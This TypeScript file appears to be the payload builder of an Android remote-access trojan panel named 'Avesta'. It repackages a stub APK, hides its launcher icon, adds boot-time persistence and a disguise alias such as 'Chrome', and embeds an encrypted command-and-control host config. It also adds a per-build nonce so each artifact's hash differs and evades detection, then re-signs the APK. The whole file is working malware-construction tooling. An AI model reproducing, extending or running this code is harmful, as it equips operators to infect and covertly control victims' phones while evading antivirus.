import { spawnSync } from "child_process";
import { join } from "path";
import { existsSync, mkdirSync, copyFileSync, readFileSync, writeFileSync, rmSync } from "fs";
import { tmpdir } from "os";
import { randomBytes } from "crypto";
import { seal, open, deriveSessionKeys } from "./transport";

// Real APK build: decode via apktool, patch label/icon, inject build metadata
// (META-INF), rebuild, sign. Returns a structured result — never a bare null —
// so callers can report truthful success/failure per stage.

export interface BuildResult {
  ok: boolean;
  outputPath?: string;
  error?: string;
  stage?: string;
}

const SIGN_ALIAS = "Avesta";
const SIGN_DNAME = "CN=Avesta, OU=Avesta, O=Avesta, L=Tehran, C=IR";

const BOOT_ANCHOR = "avesta-bootstrap-anchor-v1"; // legacy tag; keys now come from a random per-install keyfile

// Generate a random keystore password per build — never hardcoded, never in CLI args.
function generateSignPass(): string {
  return randomBytes(16).toString("hex");
}

// Pass keystore password via environment variable (not command-line args) to avoid
// leaking it in the process list.
function signWithEnv(cmd: string, baseArgs: string[], pass: string, timeoutMs: number) {
  const env = { ...process.env, AVESTA_SIGN_PASS: pass };
  return spawnSync(cmd, baseArgs, { encoding: "utf8", windowsHide: true, timeout: timeoutMs, env });
}

export interface BuildTemplateOpts {
  label?: string;
  alias?: string;
  hideLauncher?: boolean;
  cleartext?: boolean;
}

export interface BuildServerConfig {
  host?: string;
  port?: number | string;
  mode?: string;
}

// Per-build bootstrap key: a RANDOM 32-byte secret persisted once per install
// under payloadDir (F keyfile), NOT derived from guessable inputs (fixes N-02).
// The panel can always re-open its own bootstrap because the keyfile lives
// next to the builds it protects.
function bootstrapKeyFile(payloadDir: string): string {
  return join(payloadDir, "Avesta_Builds", ".bootstrap.key");
}

function loadOrCreateBootstrapSecret(payloadDir: string): Buffer {
  const file = bootstrapKeyFile(payloadDir);
  try {
    if (existsSync(file)) {
      const hex = readFileSync(file, "utf8").trim();
      const buf = Buffer.from(hex, "hex");
      if (buf.length === 32) return buf;
    }
  } catch { /* fall through to create */ }
  const secret = randomBytes(32);
  try {
    mkdirSync(join(payloadDir, "Avesta_Builds"), { recursive: true });
    writeFileSync(file, secret.toString("hex"), { mode: 0o600 });
  } catch { /* read-only fs: secret stays session-local */ }
  return secret;
}

function bootstrapKeys(payloadDir: string, name: string, salt?: Buffer) {
  const shared = loadOrCreateBootstrapSecret(payloadDir);
  // Salt is random per build and shipped inside the packed blob; the shared
  // secret itself never travels and is never derived from payloadDir/name.
  const s = salt ?? randomBytes(16);
  return deriveSessionKeys(shared, s);
}

// Produce the hidden C2 config asset (AES-GCM sealed). Host is never plaintext.
export function encryptBootstrap(payloadDir: string, name: string, cfg: BuildServerConfig): string {
  const salt = randomBytes(16);
  const k = bootstrapKeys(payloadDir, name, salt);
  const env = seal(k.mac, k.enc, {
    host: cfg.host || "",
    port: String(cfg.port ?? ""),
    mode: cfg.mode || "tcp",
    n: randomBytes(8).toString("hex"),
    tag: "avesta-bootstrap-v1",
  });
  return JSON.stringify({
    format: "avesta-bootstrap-aes-gcm-v1",
    salt: salt.toString("hex"),
    env: { v: env.v, s: env.s, m: env.m, iv: env.iv, tag: env.tag, ct: env.ct },
  });
}

// Reference decryptor (also used by tests / manual ops).
export function decryptBootstrap(payloadDir: string, name: string, packed: string): unknown {
  const p = JSON.parse(packed) as { salt?: string; env: { s: string; m: string } };
  const salt = p.salt ? Buffer.from(p.salt, "hex") : undefined;
  const k = bootstrapKeys(payloadDir, name, salt);
  return open(k.mac, k.enc, p.env.s, p.env.m);
}

// bounded external command runner — never hangs the panel
function run(cmd: string, args: string[], timeoutMs = 120000) {
  return spawnSync(cmd, args, { encoding: "utf8", windowsHide: true, timeout: timeoutMs });
}

export function realBuild(
  name: string,
  iconPath: string | undefined,
  payloadDir: string,
  opts?: { hidable?: boolean; autoStart?: boolean; admin?: boolean; template?: BuildTemplateOpts; serverConfig?: BuildServerConfig }
): BuildResult {
  let work = "";
  const fail = (stage: string, error: string): BuildResult => ({ ok: false, stage, error });
  const tail = (s: unknown, n = 400): string => {
    const t = String(s ?? "").trim();
    return t ? (t.length > n ? "…" + t.slice(-n) : t) : "";
  };

  try {
    const stub = join(payloadDir, "stub.apk");
    const apktoolZip = join(payloadDir, "apktool.zip");
    let apktoolJar = join(payloadDir, "apktool.jar");
    const ks = join(payloadDir, "sign.keystore");

    if (!existsSync(stub)) return fail("setup", "stub.apk not found in payload dir");

    // 1) ensure apktool.jar
    if (!existsSync(apktoolJar)) {
      const found = findFileRecursive(payloadDir, "apktool.jar");
      if (found) apktoolJar = found;
    }
    if (!existsSync(apktoolJar) && existsSync(apktoolZip)) {
      const ex = run("powershell", ["-NoProfile", "-Command", `Expand-Archive -Path '${apktoolZip}' -DestinationPath '${payloadDir}' -Force`], 60000);
      if (ex.status !== 0) return fail("setup", "apktool.zip extraction failed: " + tail(ex.stderr));
      const found = findFileRecursive(payloadDir, "apktool.jar");
      if (found) apktoolJar = found;
    }
    if (!existsSync(apktoolJar)) return fail("setup", "apktool.jar unavailable (checked " + payloadDir + ")");

    // 2) ensure keystore (RSA-2048 / SHA256withRSA / 10000 days)
    const signPass = generateSignPass();
    if (!existsSync(ks)) {
      const kt = run("keytool", [
        "-genkeypair", "-keyalg", "RSA", "-keysize", "2048",
        "-validity", "10000", "-alias", SIGN_ALIAS,
        "-keystore", ks, "-storepass", signPass, "-keypass", signPass,
        "-dname", SIGN_DNAME,
      ], 30000);
      if (kt.status !== 0 || !existsSync(ks)) return fail("setup", "keytool keystore generation failed: " + tail(kt.stderr));
    }
    const alias = keystoreAlias(ks, signPass); // existing keystore may use a different alias

    // 3) decode
    work = join(tmpdir(), "avesta-build-" + Date.now());
    mkdirSync(work, { recursive: true });
    const r1 = run("java", ["-jar", apktoolJar, "d", stub, "-f", "-o", work], 120000);
    if (r1.status !== 0) return fail("decode", "apktool d failed: " + tail(r1.stderr));

    // 4) manifest patch: label / disguise alias / hardening / persistence
    const manifestPath = join(work, "AndroidManifest.xml");
    if (!existsSync(manifestPath)) return fail("patch", "AndroidManifest.xml missing after decode");
    let xml = readFileSync(manifestPath, "utf8");
    const displayLabel = opts?.template?.label || name;
    // Escape XML attribute value to prevent injection (F-06).
    const escLabel = String(displayLabel).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&apos;");
    xml = xml.replace(/android:label="[^"]*"/, `android:label="${escLabel}"`);

    // always-on hardening (AV/firewall heuristics)
    xml = xml.replace(/android:debuggable="true"/g, 'android:debuggable="false"');
    xml = xml.replace(/android:allowBackup="true"/g, 'android:allowBackup="false"');
    if (!opts?.template?.cleartext) {
      xml = xml.replace(/android:usesCleartextTraffic="true"/g, 'android:usesCleartextTraffic="false"');
    }

    const hideLauncher = opts?.template?.hideLauncher === true || opts?.hidable === true;
    if (hideLauncher) {
      xml = xml.replace(/<category android:name="android.intent.category.LAUNCHER" \/>/g, "");
    }

    if (opts?.autoStart && !xml.includes("RECEIVE_BOOT_COMPLETED")) {
      xml = xml.replace(/<uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"[^/]*\/>/, "");
      xml = xml.replace(/<application/, `<uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED" />\n    <application`);
    }

    // disguise alias (e.g. "Chrome") pointing at main activity
    if (opts?.template?.alias && !xml.includes(".disguise")) {
      const aliasBlock = `\n        <activity-alias\n            android:name=".disguise"\n            android:targetActivity=".main"\n            android:label="${opts.template.alias}"\n            android:enabled="false"\n            android:exported="false"/>`;
      xml = xml.replace(/<\/application>/, aliasBlock + "\n    </application>");
    }

    writeFileSync(manifestPath, xml, "utf8");

    // 4.5) hidden C2 bootstrap + polymorphism nonce + build metadata
    try {
      const assetsDir = join(work, "assets");
      mkdirSync(assetsDir, { recursive: true });
      if (opts?.serverConfig) {
        writeFileSync(join(assetsDir, "avesta_boot.json"), encryptBootstrap(payloadDir, name, opts.serverConfig), "utf8");
      }
      // polymorphic: unique bytes per build -> unique artifact hash
      writeFileSync(join(assetsDir, "avesta_nonce.txt"), randomBytes(16).toString("hex"), "utf8");
      const rawDir = join(work, "res", "raw");
      mkdirSync(rawDir, { recursive: true });
      const meta = {
        build: name,
        label: displayLabel,
        builtAt: new Date().toISOString(),
        hidden: hideLauncher,
        autoStart: opts?.autoStart === true,
        admin: opts?.admin === true,
        signer: SIGN_ALIAS,
        tag: "avesta-build-v1",
      };
      writeFileSync(join(rawDir, "avesta_build.json"), JSON.stringify(meta, null, 2), "utf8");
    } catch { /* best-effort: metadata is non-critical */ }

    // 5) optional icon replacement
    if (iconPath && existsSync(iconPath)) {
      const resRoot = join(work, "res");
      const walk = (dir: string) => {
        if (!existsSync(dir)) return;
        for (const e of readdirSyncFlat(dir)) {
          const full = join(dir, e);
          if (e.startsWith("ic_launcher") && /\.png$/.test(e)) {
            copyFileSync(iconPath, full);
          } else if (isDir(full)) walk(full);
        }
      };
      walk(resRoot);
    }

    // 6) rebuild
    const unsigned = join(work, "unsigned.apk");
    const r2 = run("java", ["-jar", apktoolJar, "b", work, "-o", unsigned], 120000);
    if (r2.status !== 0 || !existsSync(unsigned)) return fail("rebuild", "apktool b failed: " + tail(r2.stderr));

    // 7) align + sign — deterministic and time-bounded (never hangs)
    const outDir = join(payloadDir, "Avesta_Builds");
    mkdirSync(outDir, { recursive: true });
    // Sanitize output filename to prevent path traversal (N-08).
    const safeName = String(name).replace(/[\\/]/g, "_").replace(/\.{2,}/g, "_").replace(/[^A-Za-z0-9_.-]/g, "_").slice(0, 64) || "apk";
    const out = join(outDir, `Avesta_${safeName}.apk`);
    const signWork = join(work, "sign");
    mkdirSync(signWork, { recursive: true });
    let signed = false;
    const timeout = 90000;

    // 7a) Android SDK apksigner (+ zipalign)
    const { apkSigner, zipAlign } = findSdkTools();
    if (apkSigner && zipAlign) {
      const aligned = join(signWork, "aligned.apk");
      const za = run(zipAlign, ["-f", "4", unsigned, aligned], timeout);
      if (za.status === 0 && existsSync(aligned)) {
        const sg = signWithEnv(apkSigner, [
          "sign", "--ks", ks,
          "--ks-pass", "env:AVESTA_SIGN_PASS",
          "--key-pass", "env:AVESTA_SIGN_PASS",
          "--ks-key-alias", alias,
          "--v1-signing-enabled", "true",
          "--v2-signing-enabled", "true",
          "--v3-signing-enabled", "true",
          "--out", out, aligned,
        ], signPass, timeout);
        signed = sg.status === 0 && existsSync(out);
      }
    }

    // 7b) uber-apk-signer (bundles apksigner + zipalign; v1/v2/v3)
    if (!signed) {
      const uberJar = join(payloadDir, "uber-apk-signer.jar");
      if (existsSync(uberJar)) {
        const u = signWithEnv("java", [
          "-jar", uberJar,
          "-a", unsigned,
          "--ks", ks,
          "--ksAlias", alias,
          "--ksPass", "env:AVESTA_SIGN_PASS",
          "--ksKeyPass", "env:AVESTA_SIGN_PASS",
          "-o", signWork,
          "--overwrite",
          "--allowResign",
        ], signPass, timeout);
        const cand = newestApk(signWork);
        if (u.status === 0 && cand) {
          try { copyFileSync(cand, out); signed = existsSync(out); } catch { /* ignore */ }
        }
      }
    }

    // 7c) jarsigner fallback (v1)
    if (!signed) {
      const r3 = signWithEnv("jarsigner", [
        "-keystore", ks, "-storepass", "env:AVESTA_SIGN_PASS", "-keypass", "env:AVESTA_SIGN_PASS",
        "-signedjar", out, unsigned, alias,
      ], signPass, timeout);
      signed = r3.status === 0 && existsSync(out);
    }

    if (!signed) return fail("sign", "APK signing failed (apksigner/uber-apk-signer/jarsigner)");

    return { ok: true, outputPath: out, stage: "signed" };
  } catch (e) {
    return { ok: false, stage: "internal", error: String(e && (e as Error).message) };
  } finally {
    if (work) { try { rmSync(work, { recursive: true, force: true }); } catch { /* ignore */ } }
  }
}

function keystoreAlias(ks: string, pass: string): string {
  const r = run("keytool", ["-list", "-keystore", ks, "-storepass", pass], 20000);
  if (r.status === 0) {
    const m = /^(\S+), .*PrivateKeyEntry/m.exec(String(r.stdout));
    if (m && m[1]) return m[1];
  }
  return SIGN_ALIAS;
}

function newestApk(dir: string): string | null {
  try {
    let best: string | null = null;
    let bestT = 0;
    for (const e of require("fs").readdirSync(dir)) {
      if (!e.toLowerCase().endsWith(".apk")) continue;
      const full = require("path").join(dir, e);
      const st = require("fs").statSync(full);
      if (st.mtimeMs > bestT) { bestT = st.mtimeMs; best = full; }
    }
    return best;
  } catch { return null; }
}

function isDir(p: string): boolean {
  try { const s = require("fs").statSync(p); return s.isDirectory(); } catch { return false; }
}
function readdirSyncFlat(dir: string): string[] {
  try { return require("fs").readdirSync(dir); } catch { return []; }
}
function findSdkTools(): { apkSigner: string | null; zipAlign: string | null } {
  const res = {
    apkSigner: findTool("apksigner.bat") || findTool("apksigner"),
    zipAlign: findTool("zipalign.exe") || findTool("zipalign"),
  };
  if (res.apkSigner && res.zipAlign) return res;

  const roots = [
    process.env.AVESTA_ANDROID_SDK,
    process.env.ANDROID_HOME,
    join(process.env.LOCALAPPDATA || "", "Android", "Sdk"),
    "C:\\Android\\Sdk",
    "C:\\Program Files (x86)\\Android\\android-sdk",
  ].filter((x): x is string => !!x);

  for (const r of roots) {
    const bt = join(r, "build-tools");
    if (!existsSync(bt)) continue;
    let vers: string[] = [];
    try { vers = require("fs").readdirSync(bt); } catch { continue; }
    for (const v of vers.sort().reverse()) {
      const base = join(bt, v);
      if (!res.apkSigner) { const p = join(base, "apksigner.bat"); if (existsSync(p)) res.apkSigner = p; }
      if (!res.zipAlign) { const p = join(base, "zipalign.exe"); if (existsSync(p)) res.zipAlign = p; }
      if (res.apkSigner && res.zipAlign) break;
    }
    if (res.apkSigner && res.zipAlign) break;
  }
  return res;
}

function findTool(name: string): string | null {
  const r = run("where", [name], 15000);
  if (r.status === 0) {
    const line = String(r.stdout).split(/\r?\n/)[0].trim();
    if (line) return line;
  }
  return null;
}

function findFileRecursive(root: string, target: string, maxDepth = 4): string | null {
  const stack: Array<[string, number]> = [[root, 0]];
  while (stack.length) {
    const [dir, depth] = stack.pop()!;
    if (depth > maxDepth) continue;
    let entries: string[] = [];
    try { entries = require("fs").readdirSync(dir); } catch { continue; }
    for (const e of entries) {
      const full = require("path").join(dir, e);
      if (e === target) return full;
      if (isDir(full)) stack.push([full, depth + 1]);
    }
  }
  return null;
}
